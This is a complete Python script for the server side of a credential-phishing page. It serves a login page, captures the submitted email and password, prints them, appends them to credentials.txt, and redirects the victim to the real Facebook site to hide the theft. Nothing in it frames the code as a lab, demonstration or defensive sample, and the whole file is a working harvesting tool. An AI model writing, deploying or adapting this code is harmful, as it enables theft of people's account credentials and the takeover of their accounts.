from http.server import HTTPServer, SimpleHTTPRequestHandler
import urllib.parse

class MyHandler(SimpleHTTPRequestHandler):
    def do_GET(self):
        if self.path == '/':
            self.path = '/index.html'
        return SimpleHTTPRequestHandler.do_GET(self)
    
    def do_POST(self):
        if self.path == '/post.php':
            content_length = int(self.headers['Content-Length'])
            post_data = self.rfile.read(content_length)
            fields = urllib.parse.parse_qs(post_data.decode('utf-8'))
            
            email = fields.get('email', [''])[0]
            password = fields.get('password', [''])[0]
            
            print(f"\n=== Login Attempt ===")
            print(f"Email: {email}")
            print(f"Password: {password}")
            print("====================\n")
            
            # Save to file
            with open('credentials.txt', 'a') as f:
                f.write(f"Email: {email} | Password: {password}\n")
            
            # Redirect to real Facebook
            self.send_response(302)
            self.send_header('Location', 'https://www.facebook.com')
            self.end_headers()

print("Server starting on http://localhost:5051")
httpd = HTTPServer(('localhost', 5051), MyHandler)
httpd.serve_forever()